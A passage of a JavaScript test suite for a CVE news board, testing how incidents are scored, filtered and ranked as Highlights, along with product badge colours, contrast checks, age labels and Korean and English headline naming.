  assert.deepEqual(filterFromQuery(''), { picks: [], query: '', risk: [], kev: false, from: '', to: '', cvssMin: 0, cve: '', has: [], sort: 'new' });
  // a search of spaces is no search; words keep their inner spaces
  assert.equal(filterFromQuery('q=+++').query, '');
  assert.equal(filterFromQuery('q=+heap+overflow+').query, 'heap overflow');
});

test('does not reorder the caller\'s array', () => {
  const incidents = [incident('CVE-2026-1', '2026-11-01T00:00:00Z'), incident('CVE-2026-2', '2026-11-02T00:00:00Z')];
  filterBoard(incidents);
  assert.deepEqual(incidents.map((i) => i.id), ['CVE-2026-1', 'CVE-2026-2']);
});

const NOW = new Date('2026-11-07T12:00:00Z').getTime();
const daysAgo = (d) => new Date(NOW - d * 24 * 60 * 60 * 1000).toISOString().replace('.000Z', 'Z');

test('Highlights are 위험 or above from the last seven days, by score: half a CVSS point outweighs half a day', () => {
  // Twelve recent Incidents, CVSS 4.5 to 10.0, half a day apart, newest has the lowest score; one older Incident
  // scores highest. Half a point (2.5) outweighs half a day (0.71).
  const recent = Array.from({ length: 12 }, (_, n) => ({ ...incident(`CVE-2026-${100 + n}`, daysAgo(6 - n / 2)), cvss: 10 - n / 2 }));
  const old = { ...incident('CVE-2026-1', daysAgo(8)), cvss: 10, kev: true };
  const { highlights, list } = filterBoard([...recent, old], [], '', NOW);
  // CVSS 6.5 and below (CVE-2026-107 on) are 참고 and stay in the list only.
  assert.deepEqual(ids(highlights), ['CVE-2026-100', 'CVE-2026-101', 'CVE-2026-102', 'CVE-2026-103', 'CVE-2026-104',
    'CVE-2026-105', 'CVE-2026-106']);
  assert.equal(list.length, 13);
});

// One score in that order. 11-22: HN points and a curator issue add attention (up to 8), below urgency's 12.
test('the score leads, then wide use, then urgency; HN buzz and a curator add attention', () => {
  const advisory = [{ kind: 'cve_record', url: '' }, { kind: 'advisory', url: '' }];
  const chrome = { ...incident('CVE-2026-200', daysAgo(1)), cvss: 9.0, known: 'Chrome', known_tier: 1, mentions: advisory }; // 45 + 14 + 3
  const critical = { ...incident('CVE-2026-204', daysAgo(1)), cvss: 9.8 }; // 49 + 3
  const kev = { ...incident('CVE-2026-201', daysAgo(1)), cvss: 7.5, kev: true }; // 37.5 + 12
  const buzz = { ...incident('CVE-2026-202', daysAgo(1)), cvss: 7.5, mentions: [{ kind: 'discussion', url: '', points: 640 }, { kind: 'curator', url: '' }] }; // + 3 + 2
  const plain = { ...incident('CVE-2026-203', daysAgo(1)), cvss: 7.5 };
  const notice = incident('CVE-2026-205', daysAgo(1));
  assert.deepEqual(ids(filterBoard([notice, plain, buzz, kev, critical, chrome], [], '', NOW).highlights),
    ['CVE-2026-200', 'CVE-2026-204', 'CVE-2026-201', 'CVE-2026-202', 'CVE-2026-203']); // the 참고 row is not one
  assert.ok(Math.abs(highlightScore(buzz, NOW) - highlightScore(plain, NOW) - 5) < 1e-9);
});

// Many-CVE releases (FFmpeg, 331 Mentions) filled all four pins over exploited Incidents. 11-22: kinds of source
// count, never their number.
test('the number of Mentions counts for nothing: a 9.8 release with 300 stays ahead of an exploited 5.3', () => {
  const many = (n) => Array.from({ length: n }, () => ({ kind: 'advisory', url: '' }));
  const release = { ...incident('CVE-2026-211', daysAgo(1)), cvss: 9.8, mentions: many(300) };
  const kev = { ...incident('CVE-2026-212', daysAgo(2)), cvss: 5.3, kev: true, mentions: many(2) };
  assert.equal(highlightScore(release, NOW), highlightScore({ ...release, mentions: many(10) }, NOW));
  assert.equal(highlightScore(release, NOW), highlightScore({ ...release, mentions: [] }, NOW));
  assert.deepEqual(ids(filterBoard([release, kev], [], '', NOW).highlights), ['CVE-2026-211', 'CVE-2026-212']);
});

test('the Highlights run by score whatever the sort', () => {
  // The older 9.0 heads the risk and CVSS sorts; by score the newer 8.5 leads (three days' 9.7 over 2.5 points and 긴급's 3).
  const older = { ...incident('CVE-2026-221', daysAgo(3)), cvss: 9 };
  const newer = { ...incident('CVE-2026-222', daysAgo(0)), cvss: 8.5, mentions: [{ kind: 'cve_record', url: '' }, { kind: 'advisory', url: '' }] };
  assert.ok(highlightScore(newer, NOW) > highlightScore(older, NOW));
  for (const sort of ['new', 'risk', 'cvss']) {
    assert.deepEqual(ids(filterBoard([older, newer], [], '', NOW, { sort }).highlights), ['CVE-2026-222', 'CVE-2026-221'], sort);
  }
});

test('an Incident older than seven days leaves the Highlights and stays in the list', () => {
  const kev = { ...incident('CVE-2026-301', '2026-11-01T12:00:00Z'), kev: true };
  const at = (iso) => filterBoard([kev], [], '', new Date(iso).getTime());
  assert.deepEqual(ids(at('2026-11-08T12:00:00Z').highlights), ['CVE-2026-301']); // exactly seven days
  assert.deepEqual(ids(at('2026-11-08T12:00:01Z').highlights), []);
  assert.deepEqual(ids(at('2026-11-08T12:00:01Z').list), ['CVE-2026-301']);
});

test('Highlights count the seven days from when the news was published, not when the Board first saw it', () => {
  const old = { ...incident('CVE-2026-83844', daysAgo(1)), published: daysAgo(26), cvss: 9.8 };
  const fresh = { ...incident('CVE-2026-1002', daysAgo(1)), cvss: 9.8 }; // no publish time: the first sighting counts
  const { highlights, list } = filterBoard([old, fresh], [], '', NOW);
  assert.deepEqual(ids(highlights), ['CVE-2026-1002']);
  assert.deepEqual(ids(list).sort(), ['CVE-2026-1002', 'CVE-2026-83844']);
});

test('Product picks and search narrow the Highlights too', () => {
  // All four score the same, so they rank newest first: CVE-2024-6387 (1 day old) to CVE-2026-120839 (4 days). Since 11-17
  // CVE-2024-6387 is an old event (a 2024 CVE in 2026) and stays out of the Highlights, though it stays on the Board.
  const recent = board.map((i, n) => ({ ...i, first_seen: daysAgo(n + 1), cvss: 9 }));
  assert.deepEqual(ids(filterBoard(recent, [], '', NOW).highlights), ['CVE-2026-1001', 'CVE-2026-120984', 'CVE-2026-120839']);
  assert.deepEqual(ids(filterBoard(recent, [openssh.id], '', NOW).highlights), ['CVE-2026-1001']);
  assert.deepEqual(ids(filterBoard(recent, [], 'keycloak', NOW).highlights), ['CVE-2026-120984']);
  assert.deepEqual(ids(filterBoard(recent, [keycloak.id], 'race', NOW).highlights), []);
});

test('주요 사건 holds only 위험 or above: a 참고 row stays in the list', () => {
  const notice = { ...incident('CVE-2026-601', daysAgo(1)), cvss: 5.3 };
  const high = { ...incident('CVE-2026-602', daysAgo(1)), cvss: 7.1 };
  const { highlights, list } = filterBoard([notice, high], [], '', NOW);
  assert.deepEqual(ids(highlights), ['CVE-2026-602']);
  assert.equal(list.length, 2);
});

test('a story seen only on HN, with no score, is never a Highlight however many points, and stays in the list', () => {
  // The real 2026-11-08 run: general security news with no CVE and no Product filled the Highlights.
  const story = (item, points) => ({ id: `https://news.ycombinator.com/item?id=${item}`, cves: [], first_seen: daysAgo(1),
    mentions: [{ kind: 'discussion', url: `https://news.ycombinator.com/item?id=${item}`, points }, { kind: 'writeup', url: `https://example.com/${item}` }],
    brief: { text: `story ${item}`, lead: '' } });
  const plain = incident('CVE-2026-501', daysAgo(2));
  const { highlights, list } = filterBoard([story(1, 23), story(2, 99), story(3, 100), plain], [], '', NOW);
  assert.deepEqual(ids(highlights), []); // 참고 level: 주요 사건 holds 위험 and above only
  assert.equal(list.length, 4);
});

test('the sshole replay Incident is a Highlight, after ten CVSS 9.8 Incidents', () => {
  const sshole = JSON.parse(readFileSync(new URL('./fixtures/board/sshole.json', import.meta.url)));
  const critical = Array.from({ length: 10 }, (_, n) => ({ ...incident(`CVE-2026-40${n}`, daysAgo(1)), cvss: 9.8 }));
  const { highlights } = filterBoard([...critical, { ...sshole, cvss: 8.1 }], [], '', NOW); // its NVD score; the fixture is a Brief
  assert.equal(highlights.length, 11);
  assert.equal(highlights[10].id, sshole.id);
});

// The week had eleven exploited Incidents and the eleventh was cut off at ten. Twenty, whatever the number of
// exploited rows (before, every exploited row came first).
test('Highlights are HIGHLIGHTS at most, and exploited rows come in by their score, not by a place', () => {
  const week = (exploited, plain) => [
    ...Array.from({ length: exploited }, (_, n) => ({ ...incident(`CVE-2026-7${String(n).padStart(3, '0')}`, daysAgo(1 + n / 10)), kev: true })),
    ...Array.from({ length: plain }, (_, n) => ({ ...incident(`CVE-2026-8${String(n).padStart(3, '0')}`, daysAgo(1 + n / 10)), cvss: 9.8 })),
  ];
  const chosen = (list) => filterBoard(list, [], '', NOW).highlights;
  assert.equal(chosen(week(3, 20)).length, HIGHLIGHTS);
  assert.equal(chosen(week(25, 5)).length, HIGHLIGHTS);
  // Unscored exploited counts 9.0 + 12, over a plain 9.8's 49 + 3 of the same age; recency lets the plain ones in after
  // the exploited rows older than about 2.4 days (the 15th on).
  assert.ok(chosen(week(25, 5)).slice(0, 14).every(isExploited));
  assert.equal(chosen(week(2, 4)).length, 6);
});

// A CVSS 9.6 Zoom Workplace flaw ranked 265th of 890; nothing in the score says a product is widely used. The
// Pipeline stamps `known`.
test('Highlights of the shared case: one score, the same pick as the Pipeline', () => {
  const kase = JSON.parse(readFileSync(new URL('./fixtures/board/highlights-case.json', import.meta.url), 'utf8'));
  const now = Date.parse(kase.now);
  assert.deepEqual(ids(filterBoard(kase.incidents, [], '', now).highlights), kase.expected);
  const plain = kase.incidents.map(({ known, ...i }) => i);
  assert.deepEqual(ids(filterBoard(plain, [], '', now).highlights), kase.expected_without_known);
  // The other Zoom row, the 'high' Edge row and the 'notice' Firefox row stay ordinary rows.
  assert.equal(filterBoard(kase.incidents, [], '', now).list.length, kase.incidents.length);
  // Eighteen exploited 5.x rows no longer fill the list.
  assert.deepEqual(ids(filterBoard(kase.capped.incidents, [], '', now).highlights), kase.capped.expected);
  // A KEV listing this week does not bring an older Incident in.
  assert.deepEqual(ids(filterBoard(kase.kev_week.incidents, [], '', now).highlights), kase.kev_week.expected);
  // An old event is no Highlight (all CVEs two or more years old, or an event date over 14 days back).
  assert.deepEqual(ids(filterBoard(kase.old_events.incidents, [], '', now).highlights), kase.old_events.expected);
  // An advisory's Critical without a score is a candidate; recency at 25 puts a fresh 7.2 over a 9.8 five days old.
  assert.deepEqual(ids(filterBoard(kase.severity.incidents, [], '', now).highlights), kase.severity.expected);
  // 11-22: a second row of one label (Fastify) or one Summary product name (MONAI Label) pays the penalty too.
  assert.deepEqual(ids(filterBoard(kase.same_product.incidents, [], '', now).highlights), kase.same_product.expected);
});

// No score yet, the official advisory's severity word sets a provisional level; the row stays drawn as Score pending,
// says where the level comes from, and the risk filter counts it under that level.
test('an advisory rated Critical or High sets a provisional level, shown dashed with the vendor word; a score wins', () => {
  const adv = (severity, extra = {}) => ({ ...incident('CVE-2026-950', daysAgo(1)), summary: { severity, severity_source: 'https://vendor/sa' }, ...extra });
  assert.deepEqual([adv('critical'), adv('high'), adv('medium'), adv('low')].map(riskLevel), ['highest', 'high', 'notice', 'notice']);
  assert.deepEqual([adv('critical'), adv('high'), adv('medium')].map(riskChoice), ['highest', 'high', 'pending']);
  assert.equal(riskLevel(adv('critical', { cvss: 5.0 })), 'notice'); // the score wins
  assert.equal(riskLevel({ ...adv('critical'), summary: { severity: 'critical', severity_source: '' } }), 'notice'); // no source
  // One short reason under the dashed sign; no 점수 대기 (the dashed edge says it). 11-20: "제조사 등급", the opened panel's
  // word, for Critical and High alike (the badge tells them apart; "제조사 Critical" stood out).
  assert.equal(pendingWhy(adv('critical'), WORDS.ko), '제조사 등급');
  assert.equal(pendingWhy(adv('high'), WORDS.ko), '제조사 등급');
  assert.equal(pendingWhy(adv('high'), WORDS.en), 'Vendor rating');
  assert.equal(pendingWhy(adv('critical'), WORDS.ja), 'ベンダー評価');
  assert.equal(pendingWhy(adv('medium'), WORDS.ko), '점수 대기');
  assert.equal(pendingWhy(adv('medium'), WORDS.ja), 'スコア待ち'); // no provisional level: Score pending as before
  // the score floor: Critical as 9.0, High as 7.0
  assert.equal(highlightScore(adv('critical'), NOW), highlightScore({ ...adv(''), cvss: 9 }, NOW));
  assert.equal(highlightScore(adv('high'), NOW), highlightScore({ ...adv(''), cvss: 7 }, NOW));
});

// Recency counts. 11-22: 15 at publication, halving every two days (25 in a straight line let a fresh single record
// beat a named flaw three days old).
test('recency: a fresh 9.0 beats a 9.8 five days old, a fresh 7.0 no longer does; a fresh 9.8 beats an exploited 9.8 three days old', () => {
  const fresh9 = { ...incident('CVE-2026-960', daysAgo(0)), cvss: 9.0 }; // 45 + 3 + 15 = 63
  const older = { ...incident('CVE-2026-961', daysAgo(5)), cvss: 9.8 }; // 49 + 3 + 2.65 = 54.65
  const fresh7 = { ...incident('CVE-2026-962', daysAgo(0)), cvss: 7.0 }; // 35 + 15 = 50
  assert.deepEqual(ids(filterBoard([older, fresh7, fresh9], [], '', NOW).highlights), ['CVE-2026-960', 'CVE-2026-961', 'CVE-2026-962']);
  const freshPlain = { ...incident('CVE-2026-963', daysAgo(0)), cvss: 9.8 }; // 49 + 3 + 15 = 67
  const kev3 = { ...incident('CVE-2026-964', daysAgo(3)), cvss: 9.8, kev: true }; // 49 + 12 + 5.30 = 66.30
  const kev2 = { ...incident('CVE-2026-965', daysAgo(2)), cvss: 9.8, kev: true }; // 49 + 12 + 7.5 = 68.5
  assert.deepEqual(ids(filterBoard([kev3, freshPlain, kev2], [], '', NOW).highlights), ['CVE-2026-965', 'CVE-2026-963', 'CVE-2026-964']);
  // halves every two days: day 0 to 2 costs 7.5, day 2 to 4 costs 3.75
  const at = (d) => highlightScore({ ...older, published: daysAgo(d) }, NOW);
  assert.ok(Math.abs(at(0) - at(2) - 7.5) < 1e-6);
  assert.ok(Math.abs(at(2) - at(4) - 3.75) < 1e-6);
});

test('wide use counts by tier: 14, 10, 5 for tier 1, 2, 3 (a label on no list as 3), nothing unlabelled or uncorroborated', () => {
  const zoom = { ...incident('CVE-2026-901', daysAgo(1)), cvss: 9.6, mentions: [{ kind: 'cve_record', url: '' }, { kind: 'advisory', url: '' }] };
  const plus = (extra) => Math.round(1e6 * (highlightScore({ ...zoom, ...extra }, NOW) - highlightScore(zoom, NOW))) / 1e6;
  assert.deepEqual([plus({ known: 'Chrome', known_tier: 1 }), plus({ known: 'Zoom', known_tier: 2 }), plus({ known: 'Dokploy', known_tier: 3 }),
    plus({ known: 'Widely used, on no list' }), plus({ known_tier: 1 })], [14, 10, 5, 5, 0]);
  assert.equal(plus({ kev: true }), 9); // exploited +12 in place of 긴급's +3
  // 11-22: told by its CVE record, write-ups and repos only, a labelled row is not corroborated: no wide use, unless exploited
  const bare = [{ kind: 'cve_record', url: '' }, { kind: 'writeup', url: '' }, { kind: 'repo', url: '' }];
  assert.equal(plus({ known: 'Chrome', known_tier: 1, mentions: bare }), 0);
  assert.equal(plus({ known: 'Chrome', known_tier: 1, mentions: bare, kev: true }), 14 + 9);
  for (const kind of ['notice', 'curator', 'discussion']) assert.ok(plus({ known: 'Chrome', known_tier: 1, mentions: [{ kind, url: '' }] }) >= 14, kind);
});


test('a Product keeps its line colour, and Products spread over the lines', () => {
  assert.equal(productLine('openbsd:openssh'), productLine('openbsd:openssh'));
  assert.ok(LINES.includes(productLine('')));
  // Six of ten real Products shared one mint line. Ids as the Board keys them (CPE, CVE record, Summary name).
  const ids = ['openbsd:openssh', 'sonicwall:sonicos', 'name:paint', 'name:cpython', 'apache:allura', 'apache:axis2',
    'forgerock:access_management', 'infinitewp:infinitewp_client', 'name:hotta studio tower of fantasy', 'name:rrd::cgi::image',
    'name:perl sql::abstract', 'openwrt:openwrt', 'alpinelinux:alpine_linux', 'microsoft:windows', 'python:python',
    'redhat:keycloak', 'dropbear_ssh_project:dropbear_ssh', 'wordpress:wordpress', 'google:chrome', 'mozilla:firefox',
    'apple:safari', 'linux:linux_kernel', 'synology:diskstation_manager', 'tp-link:archer_c6', 'iptime:firmware',
    'fortinet:fortios', 'paloaltonetworks:pan-os', 'cisco:ios_xe', 'ivanti:connect_secure', 'citrix:netscaler',
    'atlassian:confluence', 'gitlab:gitlab', 'jenkins:jenkins', 'apache:tomcat', 'nginx:nginx', 'php:php', 'nodejs:node.js',
    'oracle:java', 'vmware:esxi', 'zyxel:firmware'];
  const per = LINES.map((line) => ids.filter((id) => productLine(id) === line).length);
  assert.ok(Math.max(...per) <= (2 * ids.length) / LINES.length, `lines hold ${per}`); // at most twice a fair share
});

test('a shown name has one line, whatever Product id is behind it', () => {
  // Pairs seen live on 11-19, each one name in two colours while the line followed the id.
  const rows = [
    { products: [{ id: 'n-able:n-central', name: 'N-able N-central' }] },
    { products: [], summary: { products: ['N-able N-central'] } }, // name-only Product
    { products: [{ id: 'contrid:newsletters', name: 'Newsletters' }] },
    { products: [{ id: 'tribulant_software:newsletters', name: 'Newsletters' }] }, // two vendors, one name
    { products: [{ id: 'openstack:cinder', name: 'OpenStack Cinder' }] },
    { products: [], summary: { products: ['openstack cinder'] } }, // letter case
  ].map((r) => ({ cves: [], ...r }));
  const lines = new Map();
  for (const i of rows) for (const name of rowTags(i, 'en')) {
    const key = name.toLowerCase();
    lines.set(key, [...(lines.get(key) || []), nameLine(name)]);
  }
  assert.deepEqual([...lines.keys()].sort(), ['n-able n-central', 'newsletters', 'openstack cinder']);
  for (const [name, seen] of lines) assert.equal(new Set(seen).size, 1, name);
  assert.equal(nameLine('Google Chrome'), nameLine('Chrome')); // a known vendor in front is the same Product
  assert.equal(nameLine('WordPress'), LINES.find((l) => l.bg === '#c25bb8')); // WordPress keeps its pink line
  const names = ['OpenSSH', 'SonicOS', 'Paint', 'CPython', 'Apache Allura', 'Apache Axis2', 'ForgeRock Access Management',
    'InfiniteWP Client', 'Tower of Fantasy', 'RRD::CGI::Image', 'Perl SQL::Abstract', 'OpenWrt', 'Alpine Linux', 'Python',
    'Keycloak', 'Dropbear SSH', 'Google Chrome', 'Firefox', 'Safari', 'Linux Kernel', 'DiskStation Manager', 'Archer C6',
    'FortiOS', 'PAN-OS', 'Cisco IOS XE', 'Ivanti Connect Secure', 'NetScaler', 'Confluence', 'GitLab', 'Jenkins',
    'Apache Tomcat', 'nginx', 'PHP', 'Node.js', 'Java', 'VMware ESXi'];
  const per = LINES.map((line) => names.filter((n) => nameLine(n) === line).length);
  assert.ok(Math.max(...per) <= (2 * names.length) / LINES.length, `lines hold ${per}`); // names spread over the lines too
});

test('a Product\'s pick follows its id, so Korean and English pages filter by the same Product', () => {
  const paint = { products: [], summary: { products: ['Microsoft Paint'], platforms: ['Windows'],
    ko: { names: ['Windows 그림판'] }, en: { names: ['Microsoft Paint'] }, devices: ['TP-Link Archer'] } };
  const [ko, en] = ['ko', 'en'].map((lang) => lineKeys(paint, lang));
  assert.equal(ko.get('Windows 그림판'), 'name:paint');
  assert.equal(ko.get('Windows 그림판'), en.get('Microsoft Paint'));
  assert.equal(ko.get('TP-Link Archer'), undefined); // devices have no id: the badge keys by the model name itself
});

// WCAG relative luminance and contrast of two #rrggbb colours.
const lum = (hex) => [1, 3, 5].map((n) => parseInt(hex.slice(n, n + 2), 16) / 255)
  .map((c) => (c <= 0.04045 ? c / 12.92 : ((c + 0.055) / 1.055) ** 2.4)).reduce((s, c, n) => s + c * [0.2126, 0.7152, 0.0722][n], 0);
const contrast = (a, b) => (Math.max(lum(a), lum(b)) + 0.05) / (Math.min(lum(a), lum(b)) + 0.05);
const hue = (hex) => {
  const [r, g, b] = [1, 3, 5].map((n) => parseInt(hex.slice(n, n + 2), 16) / 255);
  const max = Math.max(r, g, b), d = max - Math.min(r, g, b);
  const h = max === r ? ((g - b) / d) % 6 : max === g ? (b - r) / d + 2 : (r - g) / d + 4;
  return { h: (h * 60 + 360) % 360, s: max ? d / max : 0 };
};

test('every line badge reads at AA and never looks like a risk colour (red, amber, grey)', () => {
  for (const { bg, ink } of LINES) {
    assert.ok(contrast(bg, ink) >= 4.5, `${bg} on ${ink}: ${contrast(bg, ink).toFixed(2)}`);
    const { h, s } = hue(bg);
    assert.ok(h > 60 && h < 330 && s > 0.3, `${bg}: hue ${h.toFixed(0)}, saturation ${s.toFixed(2)}`);
  }
});

// OKLab distance: two line colours closer than this read as the same line at badge size (11-08: #0052a4 vs #2e3a8c).
const oklab = (hex) => {
  const [r, g, b] = [1, 3, 5].map((n) => parseInt(hex.slice(n, n + 2), 16) / 255).map((c) => (c <= 0.04045 ? c / 12.92 : ((c + 0.055) / 1.055) ** 2.4));
  const [l, m, q] = [[0.4122214708, 0.5363325363, 0.0514459929], [0.2119034982, 0.6806995451, 0.1073969566], [0.0883024619, 0.2817188376, 0.6299787005]]
    .map(([x, y, z]) => Math.cbrt(x * r + y * g + z * b));
  return [0.2104542553 * l + 0.7936177850 * m - 0.0040720468 * q, 1.9779984951 * l - 2.4285922050 * m + 0.4505937099 * q, 0.0259040371 * l + 0.7827717662 * m - 0.8086757660 * q];
};
test('no two line colours are near twins', () => {
  for (const [n, a] of LINES.entries()) {
    for (const b of LINES.slice(n + 1)) {
      const [x, y] = [oklab(a.bg), oklab(b.bg)];
      const gap = Math.hypot(x[0] - y[0], x[1] - y[1], x[2] - y[2]);
      assert.ok(gap >= 0.13, `${a.bg} and ${b.bg} are ${gap.toFixed(3)} apart`);
    }
  }
});

// A Product pill is never the release group's teal nor the fold's violet, nor reads as either (the same 0.13 as two
// lines), in either theme. The group colours are read from web/board.css, where they live.
test('no line colour is a group colour or a near twin of one, in either theme', () => {
  const html = readFileSync(new URL('../web/board.css', import.meta.url), 'utf8');
  const groups = ['--patch-edge', '--fold-edge'].flatMap((name) => new RegExp(`${name}: light-dark\\((#[0-9a-f]{6}), (#[0-9a-f]{6})\\)`).exec(html).slice(1));
  assert.equal(groups.length, 4);
  for (const { bg } of LINES) {
    for (const g of groups) {
      const [x, y] = [oklab(bg), oklab(g)];
      const gap = Math.hypot(x[0] - y[0], x[1] - y[1], x[2] - y[2]);
      assert.ok(gap >= 0.13, `${bg} is ${gap.toFixed(3)} from the group colour ${g}`);
    }
  }
});

test('a row\'s age is minutes, hours or days ago, and nothing from 30 days on', () => {
  const now = Date.parse('2026-11-08T12:00:00Z');
  assert.deepEqual(relativeAge('2026-11-08T11:59:50Z', now), { value: -1, unit: 'minute' });
  assert.deepEqual(relativeAge('2026-11-08T12:05:00Z', now), { value: -1, unit: 'minute' }); // clock skew
  assert.deepEqual(relativeAge('2026-11-08T11:01:00Z', now), { value: -59, unit: 'minute' });
  assert.deepEqual(relativeAge('2026-11-08T10:00:00Z', now), { value: -2, unit: 'hour' });
  assert.deepEqual(relativeAge('2026-11-07T11:00:00Z', now), { value: -1, unit: 'day' });
  assert.deepEqual(relativeAge('2026-10-10T12:00:01Z', now), { value: -28, unit: 'day' });
  assert.equal(relativeAge('2026-10-09T12:00:00Z', now), null);
});
test('an attack a cited source reports counts as exploited; without the source it does not', () => {
  const told = { exploited: true, exploited_source: 'https://example.com/campaign' };
  const brotli = { ...incident('CVE-2026-7', '2026-11-06T00:00:00Z'), cvss: 7.5, summary: { exploited: true, poc_public: true } };
  assert.equal(isExploited(brotli), false);
  assert.equal(riskLevel(brotli), 'high'); // the level comes from CVSS as usual
  assert.equal(riskLevel({ ...brotli, cvss: undefined }), 'notice');
  assert.equal(isExploited({ ...brotli, summary: { exploited: false, exploited_source: 'https://example.com/x' } }), false);
  assert.deepEqual(exploitReason({ ...brotli, summary: told }), { kind: 'source', url: told.exploited_source });
  assert.deepEqual(exploitReason({ ...brotli, kev: true, kev_date: '2026-11-06', summary: told }), { kind: 'kev', date: '2026-11-06' });
  assert.deepEqual(exploitReason({ ...brotli, kev: true }), { kind: 'kev', date: '' }); // listed before the date was kept
  assert.equal(exploitReason(brotli), null);
});

test('an attack the sources report counts as exploited, as a KEV listing does', () => {
  const campaign = { ...incident('CVE-2026-5', '2026-11-06T00:00:00Z'), cves: [], summary: { exploited: true, exploited_source: 'https://example.com/campaign', products: [], ...Object.fromEntries(['ko', 'en'].map((l) => [l, { title: '', summary: '', conditions: [], mitigation: '' }])) } };
  const quiet = { ...incident('CVE-2026-6', '2026-11-06T00:00:00Z'), cvss: 5 };
  assert.equal(isExploited(campaign), true);
  assert.equal(isExploited({ ...quiet, kev: true }), true);
  assert.equal(isExploited(quiet), false);
  assert.equal(riskLevel(campaign), 'highest');
  assert.deepEqual(filterBoard([campaign, quiet], [], '', Date.parse('2026-11-07T00:00:00Z'), { kev: true }).list.map((i) => i.id), [campaign.id]);
  // A CVE-less story with few HN points is no Highlight, unless its sources report attacks.
  assert.deepEqual(filterBoard([campaign], [], '', Date.parse('2026-11-07T00:00:00Z')).highlights.map((i) => i.id), [campaign.id]);
});

test('an Easy headline that leaves out the product gets the row\'s first Product in front', () => {
  assert.equal(namedHeadline('서버 멈춤 위험', ['Brotli', 'Google Brotli']), 'Brotli: 서버 멈춤 위험');
  assert.equal(namedHeadline('Brotli 압축기 서버 멈춤 위험', ['Google Brotli']), 'Brotli 압축기 서버 멈춤 위험'); // a word of the name is enough
  assert.equal(namedHeadline('SonicWall VPN 장비 뚫림 위험', ['SonicWall SonicOS']), 'SonicWall VPN 장비 뚫림 위험');
  assert.equal(namedHeadline('Windows 그림판 해킹 위험', ['Windows 그림판', 'Microsoft Paint']), 'Windows 그림판 해킹 위험');
  assert.equal(namedHeadline('그림판 해킹 위험', ['Windows 그림판', 'Microsoft Paint']), '그림판 해킹 위험'); // its Korean name
  assert.equal(namedHeadline('Paint can be hacked', ['Microsoft Paint']), 'Paint can be hacked');
  // "WordPress" or "plugin" alone does not name the plugin.
  assert.equal(namedHeadline('워드프레스 플러그인 해킹 위험', ['WP Duplicate WordPress plugin']), 'WP Duplicate WordPress plugin: 워드프레스 플러그인 해킹 위험');
  assert.equal(namedHeadline('Home routers open to anyone', []), 'Home routers open to anyone'); // no Product: as it is
  // a name written with separators is found by its parts of four letters or more; a shorter part names nothing alone
  assert.equal(namedHeadline('DAFoam MCP 서버 명령 실행 문제', ['dafoam_mcp_server']), 'DAFoam MCP 서버 명령 실행 문제');
  assert.equal(namedHeadline('Brotli 압축 해제 멈춤 위험', ['Google Brotli']), 'Brotli 압축 해제 멈춤 위험');
  assert.equal(namedHeadline('서버 멈춤 위험', ['SonicWall SonicOS']), 'SonicWall SonicOS: 서버 멈춤 위험');
  assert.equal(namedHeadline('WordPress 플러그인 해킹 위험', ['WP Duplicate WordPress plugin']), 'WP Duplicate WordPress plugin: WordPress 플러그인 해킹 위험');
  assert.equal(namedHeadline('MCP 서버 명령 실행 문제', ['foo_mcp_server']), 'foo_mcp_server: MCP 서버 명령 실행 문제');
  assert.equal(namedHeadline('Log4j 원격 해킹 위험', ['apache/log4j-core']), 'Log4j 원격 해킹 위험');
});

test('a library, SDK or framework gets the "ask your app or host" version help; apps and devices do not', () => {
  const s = (products, extra = {}) => ({ summary: { products, devices: [], en: { title: '' }, ...extra } });
  assert.equal(isLibrary(s(['Google Brotli'], { library: true })), true); // the Summary says so
  assert.equal(isLibrary(s(['Qt Framework'])), true);
  assert.equal(isLibrary(s(['IBM Qiskit SDK'])), true);
  assert.equal(isLibrary(s(['Perl SQL::Abstract'])), true);
  assert.equal(isLibrary(s(['RRD::CGI::Image'])), true);
  assert.equal(isLibrary(s(['OpenSSH'])), false);
  assert.equal(isLibrary(s(['Storage TS4500 Library'], { devices: ['IBM TS4500'] })), false); // a tape library is a device
  assert.equal(isLibrary({ products: [{ id: 'zlib:zlib', name: 'zlib library' }] }), true); // no Summary yet: NVD's name
});

test('operating systems lead the tags of a row', () => {
  const lib = { summary: { products: ['CPython'], platforms: ['Windows', 'Linux'], devices: [] } };
  assert.deepEqual(rowTags(lib, 'en'), ['Windows', 'Linux', 'CPython']);
});

test('a Product that is also an operating system shows once, as the OS badge', () => {
  const campaign = { summary: { products: ['iOS', 'Android'], platforms: ['iOS', 'Android'], devices: [],
    ko: { names: ['iOS', '안드로이드'] }, en: { names: ['iOS', 'Android'] } } };
  assert.deepEqual(rowTags(campaign, 'ko'), ['Android', 'iOS']);
  assert.deepEqual(rowTags(campaign, 'en'), ['Android', 'iOS']);
});

test('one sort orders both groups: newest first, or by risk, or by score', () => {
  const a = { ...incident('CVE-2026-1', '2026-11-01T00:00:00Z'), cvss: 9.8 };
  const b = { ...incident('CVE-2026-2', '2026-11-03T00:00:00Z'), cvss: 5 };
  const c = { ...incident('CVE-2026-3', '2026-11-02T00:00:00Z'), cvss: 7.5 };
  const ids = (sort) => [a, b, c].sort(orderBy(sort)).map((i) => i.id);
  assert.deepEqual(ids('new'), ['CVE-2026-2', 'CVE-2026-3', 'CVE-2026-1']);
  assert.deepEqual(ids('risk'), ['CVE-2026-1', 'CVE-2026-3', 'CVE-2026-2']);
  assert.deepEqual(ids('cvss'), ['CVE-2026-1', 'CVE-2026-3', 'CVE-2026-2']);
});

test('a Latin display name that is not the product name falls back to it, so one Product reads one way', () => {
  const axis = { summary: { products: ['Apache Axis2/Java'], platforms: [], devices: [], ko: { names: ['Apache Axis2'] }, en: { names: ['Apache Axis2'] } } };
  assert.deepEqual(rowTags(axis, 'ko'), ['Apache Axis2/Java']);
  const paint = { summary: { products: ['Microsoft Paint'], platforms: [], devices: [], ko: { names: ['Windows 그림판'] } } };
  assert.deepEqual(rowTags(paint, 'ko'), ['Windows 그림판']); // a Korean name stays
});

test("one vendor's bulk push folds into one list item from five rows of a day, at the first row's place", () => {
  const ibm = (n, day = '2026-11-08') => ({ id: `CVE-2026-${n}`, cves: [`CVE-2026-${n}`], first_seen: `${day}T17:00:00Z`, published: `${day}T16:0${n % 10}:00Z`,
    products: [{ id: `ibm:product_${n}`, name: `Product ${n}` }], mentions: [], brief: { text: '' } });
  const other = { id: 'CVE-2026-900', cves: ['CVE-2026-900'], first_seen: '2026-11-08T17:00:00Z', published: '2026-11-08T16:30:00Z',
    products: [{ id: 'openbsd:openssh', name: 'OpenSSH' }], mentions: [], brief: { text: '' } };
  const rows = [ibm(1), other, ibm(2), ibm(3), ibm(4), ibm(5), ibm(6, '2026-11-07')];
